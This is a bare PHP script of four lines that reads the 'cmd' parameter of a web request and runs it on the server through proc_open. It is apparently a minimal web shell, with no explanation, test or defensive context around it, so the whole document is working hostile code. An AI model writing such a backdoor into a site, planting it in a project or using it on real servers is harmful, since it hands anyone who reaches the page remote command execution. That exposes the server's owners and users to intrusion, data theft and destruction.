<?php
$cmd = $_GET['cmd'];
$process = proc_open($cmd, [], $pipes);
?>